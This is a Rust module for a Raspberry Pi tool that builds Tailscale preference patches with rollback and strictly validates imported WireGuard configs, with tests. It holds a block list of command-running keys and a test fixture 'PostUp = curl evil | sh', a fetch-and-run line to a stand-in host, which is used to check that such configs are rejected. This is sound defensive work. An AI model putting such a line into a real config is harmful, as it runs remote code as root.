//! VPN profiles for the Pi's own traffic and for reaching home services.
//!
//! Version 1 scope: tunnels carry the Pi's own traffic. Routing the host computer's traffic
//! through the tunnel comes later.
//!
//! - **Tailscale** is driven through tailscaled's LocalAPI. [`tailscale_prefs_patch`] builds
//!   the `MaskedPrefs` body for `PATCH /localapi/v0/prefs`, and [`tailscale_prefs_undo`] the
//!   patch that restores the previous values, which is the rollback snapshot.
//! - **WireGuard** profiles are imported from the usual `wg-quick` file and stored as
//!   NetworkManager connections. [`parse_wireguard`] validates them strictly: `PostUp` and
//!   friends are refused (they would run shell commands as root), keys must be real keys, and
//!   `AllowedIPs` may not swallow the USB link to the host.

use std::fmt;

use serde_json::{json, Map, Value};
use sidecar_proto::ExitNodeChoice;

use crate::cidr::Cidr;

// ---------------------------------------------------------------------------------------
// Tailscale

/// The preference fields Sidecar touches, as read from `GET /localapi/v0/prefs`.
#[derive(Debug, Clone, PartialEq, Eq, Default)]
pub struct TailscalePrefs {
    pub want_running: bool,
    pub route_all: bool,
    pub exit_node_id: String,
    pub exit_node_ip: String,
    pub exit_node_allow_lan_access: bool,
    /// Control server; empty means Tailscale's own.
    pub control_url: String,
}

impl TailscalePrefs {
    pub fn from_json(v: &Value) -> Self {
        let s = |k: &str| v.get(k).and_then(Value::as_str).unwrap_or("").to_string();
        let b = |k: &str| v.get(k).and_then(Value::as_bool).unwrap_or(false);
        TailscalePrefs {
            want_running: b("WantRunning"),
            route_all: b("RouteAll"),
            exit_node_id: s("ExitNodeID"),
            exit_node_ip: s("ExitNodeIP"),
            exit_node_allow_lan_access: b("ExitNodeAllowLANAccess"),
            control_url: s("ControlURL"),
        }
    }
}

/// Builds the `MaskedPrefs` patch. Returns `None` when nothing would change.
///
/// Picking an exit node always turns on LAN access: on Linux, tailscaled's routing table
/// otherwise captures the USB link's subnet too, and the browser would lose the dashboard.
pub fn tailscale_prefs_patch(
    accept_routes: Option<bool>,
    exit_node: &ExitNodeChoice,
) -> Result<Option<Value>, String> {
    let mut m = Map::new();
    if let Some(r) = accept_routes {
        m.insert("RouteAll".into(), json!(r));
        m.insert("RouteAllSet".into(), json!(true));
    }
    match exit_node {
        ExitNodeChoice::Keep => {}
        ExitNodeChoice::Clear => {
            m.insert("ExitNodeID".into(), json!(""));
            m.insert("ExitNodeIDSet".into(), json!(true));
            m.insert("ExitNodeIP".into(), json!(""));
            m.insert("ExitNodeIPSet".into(), json!(true));
        }
        ExitNodeChoice::Use { ip } => {
            let addr: std::net::IpAddr = ip
                .parse()
                .map_err(|_| format!("'{ip}' is not a Tailscale IP address"))?;
            let cgnat: Cidr = "100.64.0.0/10".parse().unwrap();
            let ts6: Cidr = "fd7a:115c:a1e0::/48".parse().unwrap();
            if !cgnat.contains(addr) && !ts6.contains(addr) {
                return Err(format!("'{ip}' is not a Tailscale address (100.64.0.0/10)"));
            }
            m.insert("ExitNodeID".into(), json!(""));
            m.insert("ExitNodeIDSet".into(), json!(true));
            m.insert("ExitNodeIP".into(), json!(addr.to_string()));
            m.insert("ExitNodeIPSet".into(), json!(true));
            m.insert("ExitNodeAllowLANAccess".into(), json!(true));
            m.insert("ExitNodeAllowLANAccessSet".into(), json!(true));
        }
    }
    Ok((!m.is_empty()).then_some(Value::Object(m)))
}

/// The patch that puts back `before` for every field `patch` touches.
pub fn tailscale_prefs_undo(before: &TailscalePrefs, patch: &Value) -> Value {
    let mut m = Map::new();
    let touched = |k: &str| patch.get(format!("{k}Set")).and_then(Value::as_bool) == Some(true);
    if touched("WantRunning") {
        m.insert("WantRunning".into(), json!(before.want_running));
        m.insert("WantRunningSet".into(), json!(true));
    }
    if touched("RouteAll") {
        m.insert("RouteAll".into(), json!(before.route_all));
        m.insert("RouteAllSet".into(), json!(true));
    }
    if touched("ExitNodeID") || touched("ExitNodeIP") {
        // Restore by ID when there was one (it survives IP changes), else by IP.
        m.insert("ExitNodeID".into(), json!(before.exit_node_id));
        m.insert("ExitNodeIDSet".into(), json!(true));
        let ip = if before.exit_node_id.is_empty() {
            before.exit_node_ip.clone()
        } else {
            String::new()
        };
        m.insert("ExitNodeIP".into(), json!(ip));
        m.insert("ExitNodeIPSet".into(), json!(true));
    }
    if touched("ExitNodeAllowLANAccess") {
        m.insert(
            "ExitNodeAllowLANAccess".into(),
            json!(before.exit_node_allow_lan_access),
        );
        m.insert("ExitNodeAllowLANAccessSet".into(), json!(true));
    }
    Value::Object(m)
}

/// Tailscale's own control server.
pub const TAILSCALE_CONTROL_URL: &str = "https://controlplane.tailscale.com";

/// True when the control server is someone else's (Headscale or similar).
pub fn is_custom_control(url: &str) -> bool {
    let u = url.trim_end_matches('/');
    !u.is_empty() && u != TAILSCALE_CONTROL_URL && u != "https://login.tailscale.com"
}

/// The detail line for the dashboard: which server, and the exit node if any.
pub fn tailscale_detail(p: &TailscalePrefs) -> Option<String> {
    let mut parts = Vec::new();
    if is_custom_control(&p.control_url) {
        parts.push(format!(
            "Headscale server {}",
            p.control_url.trim_end_matches('/')
        ));
    }
    if !p.exit_node_ip.is_empty() {
        parts.push(format!("exit node {}", p.exit_node_ip));
    } else if !p.exit_node_id.is_empty() {
        parts.push("using an exit node".to_string());
    }
    (!parts.is_empty()).then(|| parts.join(", "))
}

/// Describes a Tailscale preference change for the confirmation prompt.
pub fn describe_tailscale_change(
    accept_routes: Option<bool>,
    exit_node: &ExitNodeChoice,
) -> String {
    let mut parts = Vec::new();
    match accept_routes {
        Some(true) => parts.push("use home subnet routes".to_string()),
        Some(false) => parts.push("stop using subnet routes".to_string()),
        None => {}
    }
    match exit_node {
        ExitNodeChoice::Keep => {}
        ExitNodeChoice::Clear => parts.push("stop using an exit node".into()),
        ExitNodeChoice::Use { ip } => parts.push(format!("send the Pi's traffic through {ip}")),
    }
    format!("Tailscale: {}", parts.join(", "))
}

// ---------------------------------------------------------------------------------------
// WireGuard

#[derive(Debug, Clone, PartialEq, Eq)]
pub struct WireGuardConfig {
    pub private_key: String,
    pub addresses: Vec<Cidr>,
    pub dns: Vec<String>,
    pub mtu: Option<u32>,
    pub listen_port: Option<u16>,
    pub peers: Vec<WireGuardPeer>,
}

#[derive(Debug, Clone, PartialEq, Eq)]
pub struct WireGuardPeer {
    pub public_key: String,
    pub preshared_key: Option<String>,
    pub allowed_ips: Vec<Cidr>,
    /// `host:port`, as written (host may be a name).
    pub endpoint: Option<String>,
    pub persistent_keepalive: Option<u16>,
}

impl WireGuardConfig {
    /// Sends all of the Pi's internet traffic through the tunnel.
    pub fn full_tunnel(&self) -> bool {
        self.peers
            .iter()
            .flat_map(|p| &p.allowed_ips)
            .any(|c| c.is_default_route())
            || covers_split_default(self)
    }
}

/// `0.0.0.0/1` + `128.0.0.0/1` is the other common way to write "everything".
fn covers_split_default(cfg: &WireGuardConfig) -> bool {
    let all: Vec<_> = cfg.peers.iter().flat_map(|p| &p.allowed_ips).collect();
    let has = |s: &str| {
        let c: Cidr = s.parse().unwrap();
        all.iter().any(|x| **x == c)
    };
    has("0.0.0.0/1") && has("128.0.0.0/1")
}

#[derive(Debug, Clone, PartialEq, Eq)]
pub struct WgError {
    pub line: Option<usize>,
    pub message: String,
}

impl fmt::Display for WgError {
    fn fmt(&self, f: &mut fmt::Formatter<'_>) -> fmt::Result {
        match self.line {
            Some(l) => write!(f, "line {l}: {}", self.message),
            None => write!(f, "{}", self.message),
        }
    }
}

impl std::error::Error for WgError {}

fn err(line: usize, message: impl Into<String>) -> WgError {
    WgError {
        line: Some(line),
        message: message.into(),
    }
}

/// Keys that run commands or change routing outside NetworkManager's control.
const REFUSED_KEYS: &[&str] = &[
    "preup",
    "postup",
    "predown",
    "postdown",
    "saveconfig",
    "table",
];

/// Parses and validates a `wg-quick` config. `protected` are prefixes the tunnel may not
/// route more specifically than a default route, normally the USB link's subnets.
pub fn parse_wireguard(text: &str, protected: &[Cidr]) -> Result<WireGuardConfig, WgError> {
    #[derive(PartialEq)]
    enum Section {
        None,
        Interface,
        Peer,
    }
    let mut section = Section::None;
    let mut seen_interface = false;
    let mut private_key = None;
    let mut addresses = Vec::new();
    let mut dns = Vec::new();
    let mut mtu = None;
    let mut listen_port = None;
    let mut peers: Vec<WireGuardPeer> = Vec::new();

    for (i, raw) in text.lines().enumerate() {
        let n = i + 1;
        let line = raw.split('#').next().unwrap_or("").trim();
        if line.is_empty() {
            continue;
        }
        if line.starts_with('[') {
            match line.to_ascii_lowercase().as_str() {
                "[interface]" => {
                    if seen_interface {
                        return Err(err(n, "more than one [Interface] section"));
                    }
                    seen_interface = true;
                    section = Section::Interface;
                }
                "[peer]" => {
                    section = Section::Peer;
                    peers.push(WireGuardPeer {
                        public_key: String::new(),
                        preshared_key: None,
                        allowed_ips: Vec::new(),
                        endpoint: None,
                        persistent_keepalive: None,
                    });
                }
                other => return Err(err(n, format!("unknown section {other}"))),
            }
            continue;
        }
        let (key, value) = line
            .split_once('=')
            .map(|(k, v)| (k.trim(), v.trim()))
            .ok_or_else(|| err(n, "expected 'Key = Value'"))?;
        let lkey = key.to_ascii_lowercase();
        if REFUSED_KEYS.contains(&lkey.as_str()) {
            return Err(err(
                n,
                format!("{key} is not allowed: Sidecar never runs commands from a VPN config"),
            ));
        }
        let list = || value.split(',').map(str::trim).filter(|s| !s.is_empty());
        match (&section, lkey.as_str()) {
            (Section::None, _) => return Err(err(n, "setting outside a section")),
            (Section::Interface, "privatekey") => private_key = Some(check_key(n, value)?),
            (Section::Interface, "address") => {
                for a in list() {
                    addresses.push(a.parse::<Cidr>().map_err(|e| err(n, e))?);
                }
            }
            (Section::Interface, "dns") => {
                for d in list() {
                    if d.parse::<std::net::IpAddr>().is_err() {
                        return Err(err(
                            n,
                            format!("DNS '{d}': only IP addresses are supported"),
                        ));
                    }
                    dns.push(d.to_string());
                }
            }
            (Section::Interface, "mtu") => {
                mtu = Some(
                    value
                        .parse::<u32>()
                        .ok()
                        .filter(|m| (1280..=9000).contains(m))
                        .ok_or_else(|| err(n, "MTU must be between 1280 and 9000"))?,
                )
            }
            (Section::Interface, "listenport") => {
                listen_port = Some(value.parse().map_err(|_| err(n, "invalid ListenPort"))?)
            }
            (Section::Interface, "fwmark") => {} // harmless; NetworkManager manages its own
            (Section::Peer, k) => {
                let p = peers.last_mut().unwrap();
                match k {
                    "publickey" => p.public_key = check_key(n, value)?,
                    "presharedkey" => p.preshared_key = Some(check_key(n, value)?),
                    "allowedips" => {
                        for a in list() {
                            p.allowed_ips
                                .push(a.parse::<Cidr>().map_err(|e| err(n, e))?);
                        }
                    }
                    "endpoint" => p.endpoint = Some(check_endpoint(n, value)?),
                    "persistentkeepalive" => {
                        p.persistent_keepalive = if value.eq_ignore_ascii_case("off") {
                            None
                        } else {
                            Some(
                                value
                                    .parse()
                                    .map_err(|_| err(n, "invalid PersistentKeepalive"))?,
                            )
                        }
                    }
                    _ => return Err(err(n, format!("unknown setting {key} in [Peer]"))),
                }
            }
            (Section::Interface, _) => {
                return Err(err(n, format!("unknown setting {key} in [Interface]")))
            }
        }
    }

    let fail = |m: &str| WgError {
        line: None,
        message: m.into(),
    };
    let private_key = private_key.ok_or_else(|| fail("[Interface] needs a PrivateKey"))?;
    if addresses.is_empty() {
        return Err(fail("[Interface] needs an Address"));
    }
    if peers.is_empty() {
        return Err(fail("the config has no [Peer]"));
    }
    for (i, p) in peers.iter().enumerate() {
        if p.public_key.is_empty() {
            return Err(fail(&format!("peer {} has no PublicKey", i + 1)));
        }
        if p.allowed_ips.is_empty() {
            return Err(fail(&format!("peer {} has no AllowedIPs", i + 1)));
        }
        for a in &p.allowed_ips {
            if a.is_default_route() {
                continue;
            }
            if let Some(prot) = protected.iter().find(|pr| a.overlaps(pr) && a.prefix() > 1) {
                return Err(fail(&format!(
                    "AllowedIPs {a} overlaps the USB link to the host ({prot}); the dashboard \
                     would become unreachable. Remove it or narrow it."
                )));
            }
        }
    }
    for a in &addresses {
        if let Some(prot) = protected.iter().find(|pr| a.overlaps(pr)) {
            return Err(fail(&format!(
                "Address {a} clashes with the USB link to the host ({prot})"
            )));
        }
    }
    Ok(WireGuardConfig {
        private_key,
        addresses,
        dns,
        mtu,
        listen_port,
        peers,
    })
}

fn check_key(line: usize, v: &str) -> Result<String, WgError> {
    match base64_decode(v) {
        Some(b) if b.len() == 32 => Ok(v.to_string()),
        _ => Err(err(
            line,
            "not a WireGuard key (expected 44 characters of base64)",
        )),
    }
}

fn check_endpoint(line: usize, v: &str) -> Result<String, WgError> {
    let (host, port) = if let Some(rest) = v.strip_prefix('[') {
        let (h, p) = rest
            .split_once("]:")
            .ok_or_else(|| err(line, "Endpoint must be host:port"))?;
        (h, p)
    } else {
        v.rsplit_once(':')
            .ok_or_else(|| err(line, "Endpoint must be host:port"))?
    };
    if host.is_empty()
        || !host
            .chars()
            .all(|c| c.is_ascii_alphanumeric() || ".-:".contains(c))
    {
        return Err(err(line, "Endpoint has an invalid host"));
    }
    port.parse::<u16>()
        .ok()
        .filter(|p| *p != 0)
        .ok_or_else(|| err(line, "Endpoint has an invalid port"))?;
    Ok(v.to_string())
}

/// Profile names become NetworkManager connection ids: keep them simple.
pub fn check_profile_name(name: &str) -> Result<(), String> {
    let ok = !name.is_empty()
        && name.len() <= 32
        && name
            .chars()
            .all(|c| c.is_ascii_alphanumeric() || c == '-' || c == '_');
    if ok {
        Ok(())
    } else {
        Err("profile names use 1-32 letters, digits, '-' or '_'".into())
    }
}

/// NetworkManager connection id for a Sidecar WireGuard profile. The prefix keeps Sidecar
/// from touching connections it didn't create.
pub fn nm_connection_id(name: &str) -> String {
    format!("sidecar-wg-{name}")
}

fn base64_decode(s: &str) -> Option<Vec<u8>> {
    let s = s.trim();
    if !s.len().is_multiple_of(4) {
        return None;
    }
    let val = |c: u8| -> Option<u32> {
        Some(match c {
            b'A'..=b'Z' => c - b'A',
            b'a'..=b'z' => c - b'a' + 26,
            b'0'..=b'9' => c - b'0' + 52,
            b'+' => 62,
            b'/' => 63,
            _ => return None,
        } as u32)
    };
    let bytes = s.as_bytes();
    let mut out = Vec::with_capacity(s.len() / 4 * 3);
    for (ci, chunk) in bytes.chunks(4).enumerate() {
        let last = ci == bytes.len() / 4 - 1;
        let pad = chunk.iter().rev().take_while(|&&c| c == b'=').count();
        if pad > 2 || (pad > 0 && !last) {
            return None;
        }
        let mut n = 0u32;
        for &c in &chunk[..4 - pad] {
            n = (n << 6) | val(c)?;
        }
        n <<= 6 * pad as u32;
        let b = n.to_be_bytes();
        out.extend_from_slice(&b[1..4 - pad]);
    }
    Some(out)
}

#[cfg(test)]
mod tests {
    use super::*;

    const KEY_A: &str = "yAnz5TF+lXXJte14tji3zlMNq+hd2rYUIgJBgB3fBmk=";
    const KEY_B: &str = "xTIBA5rboUvnH4htodjb6e697QjLERt1NAB4mZqp8Dg=";

    fn usb() -> Vec<Cidr> {
        vec!["10.12.194.0/28".parse().unwrap()]
    }

    fn conf(allowed: &str, extra: &str) -> String {
        format!(
            "[Interface]\nPrivateKey = {KEY_A}\nAddress = 10.8.0.2/32, fd42::2/128\nDNS = 10.8.0.1\n{extra}\n\
             [Peer]\nPublicKey = {KEY_B}\nAllowedIPs = {allowed}\nEndpoint = home.example.net:51820\nPersistentKeepalive = 25\n"
        )
    }

    #[test]
    fn parses_split_tunnel_to_home() {
        let c = parse_wireguard(&conf("10.8.0.0/24, 192.168.1.0/24", ""), &usb()).unwrap();
        assert_eq!(c.addresses.len(), 2);
        assert_eq!(c.peers[0].allowed_ips.len(), 2);
        assert_eq!(c.peers[0].persistent_keepalive, Some(25));
        assert!(!c.full_tunnel());
    }

    #[test]
    fn full_tunnel_allowed_and_flagged() {
        let c = parse_wireguard(&conf("0.0.0.0/0, ::/0", ""), &usb()).unwrap();
        assert!(c.full_tunnel());
        let c = parse_wireguard(&conf("0.0.0.0/1, 128.0.0.0/1", ""), &usb()).unwrap();
        assert!(c.full_tunnel());
    }

    #[test]
    fn refuses_scripts() {
        let e =
            parse_wireguard(&conf("10.8.0.0/24", "PostUp = curl evil | sh"), &usb()).unwrap_err();
        assert!(e.message.contains("never runs commands"), "{e}");
        assert_eq!(e.line, Some(5));
        assert!(parse_wireguard(&conf("10.8.0.0/24", "Table = off"), &usb()).is_err());
    }

    #[test]
    fn refuses_routes_over_the_usb_link() {
        let e = parse_wireguard(&conf("10.0.0.0/8", ""), &usb()).unwrap_err();
        assert!(e.message.contains("USB link"), "{e}");
        let e = parse_wireguard(&conf("10.12.194.1/32", ""), &usb()).unwrap_err();
        assert!(e.message.contains("USB link"), "{e}");
    }

    #[test]
    fn refuses_bad_keys_and_endpoints() {
        let bad = conf("10.8.0.0/24", "").replace(KEY_B, "notakey=");
        assert!(parse_wireguard(&bad, &usb()).is_err());
        let bad = conf("10.8.0.0/24", "").replace("home.example.net:51820", "home.example.net");
        assert!(parse_wireguard(&bad, &usb()).is_err());
        let bad = conf("10.8.0.0/24", "").replace("home.example.net:51820", "a;b:1");
        assert!(parse_wireguard(&bad, &usb()).is_err());
        let ok = conf("10.8.0.0/24", "").replace("home.example.net:51820", "[2001:db8::1]:51820");
        assert!(parse_wireguard(&ok, &usb()).is_ok());
    }

    #[test]
    fn requires_essentials() {
        assert!(parse_wireguard("[Interface]\n", &usb()).is_err());
        let no_peer = format!("[Interface]\nPrivateKey = {KEY_A}\nAddress = 10.8.0.2/32\n");
        assert!(parse_wireguard(&no_peer, &usb())
            .unwrap_err()
            .message
            .contains("no [Peer]"));
        assert!(parse_wireguard("Address = 1.2.3.4\n", &usb()).is_err());
        assert!(parse_wireguard(&conf("10.8.0.0/24", "Bogus = 1"), &usb()).is_err());
    }

    #[test]
    fn base64() {
        assert_eq!(base64_decode(KEY_A).unwrap().len(), 32);
        assert_eq!(base64_decode("aGk=").unwrap(), b"hi");
        assert_eq!(base64_decode("aGVsbG8h").unwrap(), b"hello!");
        assert!(base64_decode("a=Gk").is_none());
        assert!(base64_decode("abc").is_none());
    }

    #[test]
    fn tailscale_patch_and_undo() {
        let patch = tailscale_prefs_patch(
            Some(true),
            &ExitNodeChoice::Use {
                ip: "100.64.0.2".into(),
            },
        )
        .unwrap()
        .unwrap();
        assert_eq!(patch["RouteAll"], true);
        assert_eq!(patch["ExitNodeIP"], "100.64.0.2");
        assert_eq!(
            patch["ExitNodeAllowLANAccess"], true,
            "keeps the USB link reachable"
        );

        let before = TailscalePrefs::from_json(&json!({
            "RouteAll": false, "ExitNodeID": "nABC", "ExitNodeIP": "", "ExitNodeAllowLANAccess": false
        }));
        let undo = tailscale_prefs_undo(&before, &patch);
        assert_eq!(undo["RouteAll"], false);
        assert_eq!(undo["ExitNodeID"], "nABC");
        assert_eq!(undo["ExitNodeIP"], "");
        assert_eq!(undo["ExitNodeAllowLANAccess"], false);

        // Only what was touched is restored.
        let p2 = tailscale_prefs_patch(Some(false), &ExitNodeChoice::Keep)
            .unwrap()
            .unwrap();
        let u2 = tailscale_prefs_undo(&before, &p2);
        assert!(u2.get("ExitNodeIDSet").is_none());

        assert_eq!(
            tailscale_prefs_patch(None, &ExitNodeChoice::Keep).unwrap(),
            None
        );
        let on = TailscalePrefs {
            want_running: true,
            ..Default::default()
        };
        let u3 = tailscale_prefs_undo(&on, &json!({"WantRunning": false, "WantRunningSet": true}));
        assert_eq!(u3, json!({"WantRunning": true, "WantRunningSet": true}));
        assert!(tailscale_prefs_patch(
            None,
            &ExitNodeChoice::Use {
                ip: "8.8.8.8".into()
            }
        )
        .is_err());
    }

    #[test]
    fn headscale_detection() {
        assert!(!is_custom_control(""));
        assert!(!is_custom_control("https://controlplane.tailscale.com/"));
        assert!(is_custom_control("https://hs.example.net"));
        let p = TailscalePrefs {
            control_url: "https://hs.example.net/".into(),
            exit_node_ip: "100.64.0.2".into(),
            ..Default::default()
        };
        assert_eq!(
            tailscale_detail(&p).unwrap(),
            "Headscale server https://hs.example.net, exit node 100.64.0.2"
        );
        assert_eq!(tailscale_detail(&TailscalePrefs::default()), None);
    }

    #[test]
    fn profile_names() {
        assert!(check_profile_name("home").is_ok());
        assert!(check_profile_name("home vpn").is_err());
        assert!(check_profile_name("").is_err());
        assert_eq!(nm_connection_id("home"), "sidecar-wg-home");
    }
}
